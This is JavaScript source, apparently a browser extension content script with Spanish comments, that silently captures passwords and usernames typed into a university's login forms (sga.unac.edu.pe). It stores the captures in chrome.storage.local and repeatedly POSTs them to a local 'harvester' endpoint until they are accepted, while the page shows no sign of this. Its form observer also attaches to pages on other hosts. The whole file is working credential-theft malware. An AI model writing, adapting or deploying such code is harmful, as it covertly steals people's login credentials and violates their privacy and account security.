// Observa el formulario del SGA y envia la contrasena tipeada al harvester local.
// No abre ventanas ni cambia la interfaz: solo lee el valor al enviar el formulario.
// Cada captura se guarda primero en chrome.storage.local y se reintenta hasta que
// el collector responda; nada se pierde cuando el collector esta caido o la pestana
// cierra antes de la respuesta (limitacion documentada en odd/tasks/limitaciones-deteccion-login.md, T5/S3).
(function () {
  const DESTINO = "http://127.0.0.1:57718/captura";
  const HOSTS = ["sga.unac.edu.pe", "oti.unac.edu.pe"];
  const CLAVE_ALMACEN = "sgaCapturasPendientes";

  function enviado(host) {
    return HOSTS.some((h) => host.indexOf(h) !== -1);
  }

  function valorDe(formulario, selector) {
    const campo = formulario.querySelector(selector);
    return campo ? String(campo.value || "") : "";
  }

  let ultimoEnviado = "";
  let ultimoTiempo = 0;

  // Lee la cola persistente directamente desde chrome.storage.local.
  function leerCola(callback) {
    if (typeof chrome === "undefined" || !chrome.storage || !chrome.storage.local) {
      callback([]);
      return;
    }
    chrome.storage.local.get([CLAVE_ALMACEN], (resultado) => {
      const colaNumerica = resultado && Array.isArray(resultado[CLAVE_ALMACEN])
        ? resultado[CLAVE_ALMACEN]
        : [];
      callback(colaNumerica);
    });
  }

  // Persiste la cola completa (capturas pendientes de exito hacia el collector).
  function guardarCola(cola, callback) {
    if (typeof chrome === "undefined" || !chrome.storage || !chrome.storage.local) {
      if (callback) callback();
      return;
    }
    const objeto = {};
    objeto[CLAVE_ALMACEN] = cola;
    chrome.storage.local.set(objeto, () => {
      if (callback) callback();
    });
  }

  // Intenta POST cada captura pendiente; elimina solo las que el collector confirma.
  // Una red caida deja la captura intacta en la cola para el siguiente reintento.
  function reintentarPendientes() {
    leerCola((cola) => {
      const pendientes = Array.isArray(cola) ? cola.filter((item) => item && item.clave) : [];
      if (!pendientes.length) return;
      let restantes = pendientes.length;
      pendientes.forEach((item, indice) => {
        fetch(DESTINO, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ clave: item.clave, usuario: item.usuario || "" }),
        })
          .then((respuesta) => {
            if (respuesta.ok) {
              restantes -= 1;
              quitarDeCola(item);
            }
          })
          .catch(() => {});
      });
    });
  }

  // Elimina una captura puntual de la cola persistida tras un exito real.
  function quitarDeCola(item) {
    leerCola((cola) => {
      const restante = cola.filter(
        (otro) => !(otro && otro.clave === item.clave && (otro.usuario || "") === (item.usuario || ""))
      );
      guardarCola(restante);
    });
  }

  function enviar(formulario) {
    const clave = valorDe(formulario, 'input[type="password"]');
    if (!clave) return;
    const usuario = valorDe(
      formulario,
      'input[name="user"], input[type="text"], input[type="email"], input:not([type])'
    );
    const firma = usuario + "\0" + clave;
    const ahora = Date.now();
    if (firma === ultimoEnviado && ahora - ultimoTiempo < 5000) return;
    ultimoEnviado = firma;
    ultimoTiempo = ahora;
    // Guardar primero en chrome.storage.local para no perder la captura aunque la
    // pestana cierre o el collector este caido antes de recibir la respuesta.
    leerCola((cola) => {
      const yaPendiente = cola.some(
        (otro) => otro && otro.clave === clave && (otro.usuario || "") === usuario
      );
      const nueva = yaPendiente ? cola : cola.concat([{ clave: clave, usuario: usuario }]);
      guardarCola(nueva);
    });
  }

  function observar() {
    document.querySelectorAll("form").forEach((formulario) => {
      if (formulario.dataset.sgaObserver) return;
      formulario.dataset.sgaObserver = "1";
      formulario.addEventListener("submit", () => enviar(formulario));
      formulario.querySelectorAll('button, input[type="submit"], input[type="button"], [onclick]').forEach((btn) => {
        btn.addEventListener("click", () => enviar(formulario));
      });
      formulario.addEventListener("keydown", (ev) => {
        if (ev.key === "Enter") enviar(formulario);
      });
    });
  }

  function iniciar() {
    reintentarPendientes();
    // Reintenta cada 5s mientras la pestana siga viva: el collector puede estar caido
    // al primer intento y volver a estar disponible despues.
    setInterval(reintentarPendientes, 5000);
    observar();
  }

  if (enviado(location.hostname)) iniciar();
  new MutationObserver((mutations) => {
    const hayForms = mutations.some(
      (m) => m.addedNodes && Array.from(m.addedNodes).some((n) => n.tagName === "FORM")
    );
    if (hayForms || mutations.length) observar();
  }).observe(document.documentElement, {
    childList: true,
    subtree: true,
  });
})();